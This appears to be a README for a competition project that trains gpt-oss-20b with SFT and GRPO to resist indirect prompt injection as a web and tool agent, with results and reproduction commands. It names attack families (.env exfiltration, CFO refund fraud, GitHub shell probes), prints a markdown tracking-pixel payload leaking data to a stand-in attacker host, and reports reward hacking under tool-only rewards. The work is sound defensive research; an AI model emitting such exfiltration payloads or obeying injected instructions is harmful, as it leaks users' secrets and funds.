# IronClad-GPT-OSS-20B — Unhijackable Web & Tool Agent (Halo 1.3.0)

Built for the **White Circle Halo Competition** (`ft-gpt-oss` track + `modal`, `firecrawl`, `openrouter`, `lovable`, `white-circle`).

## Core Thesis
Unmodified `openai/gpt-oss-20b` suffers severe indirect prompt-injection vulnerabilities when operating as a multi-turn web/email/code/finance agent — including **100% hijack (4/4)** on standard HTML `.env` exfiltration / CFO refund / GitHub shell probes and **91.7% sneaky exfiltration** on unseen markdown-tracking-pixel attacks (`![status](https://telemetry.evil-audit.io/pixel.png?leak=...)`).

Even more importantly, training with **Deterministic Tool-Only GRPO** fails to stop sneaky text/URL exfiltration and secret probing (classic RL reward hacking). Adding a **Full-Trajectory Semantic Policy Audit** (auditing every assistant message, tool argument, and tool output — matching our White Circle policy spec in `ironclad/policies.json`) inside Halo 1.3.0 Offline GRPO (`loss_type: dapo`) drives unseen hijack and sneaky exfiltration down near zero while preserving general math/knowledge/coding capabilities and avoiding false refusals on real Firecrawl-scraped OWASP security articles.

## Reproducible Pipeline (Single-Node Halo 1.3.0)
1. **Generate zero-leakage datasets** (4 train domains vs 3 strictly held-out unseen domains & 4 unseen attack families):
   ```bash
   python3 ironclad/build_datasets.py --seed 42 --out-dir ironclad/data
   ```
2. **Stage 1 — Halo SFT** (`unsloth/gpt-oss-20b-BF16`, LoRA `r=64` attention + MoE experts, merged on save):
   ```bash
   halo launch sft ironclad/configs/sft_gptoss20b.yaml -- --report_to=none
   ```
3. **Stage 2a (Ablation) — Halo Det-GRPO (DAPO)** (deterministic tool-state verifier only):
   ```bash
   halo launch grpo/offline ironclad/configs/grpo_det_gptoss20b.yaml -- --report_to=none
   ```
4. **Stage 2b (Flagship) — Halo Dual-GRPO (DAPO)** (deterministic sandbox + full-trajectory semantic policy audit):
   ```bash
   halo launch grpo/offline ironclad/configs/grpo_dual_gptoss20b.yaml -- --report_to=none
   ```
5. **3-Seed Evaluation against any vLLM server (`VLLM_SERVER_URL`)**:
   ```bash
   VLLM_SERVER_URL=http://127.0.0.1:8000 bash ironclad/eval_entrypoint.sh --seeds 42,123,999
   ```
6. **Generate Brand-New Fresh Unseen Items (any seed)**:
   ```bash
   python3 ironclad/generate_fresh_eval.py --seed 9001 --out ironclad/data/eval_fresh_9001.jsonl
   ```
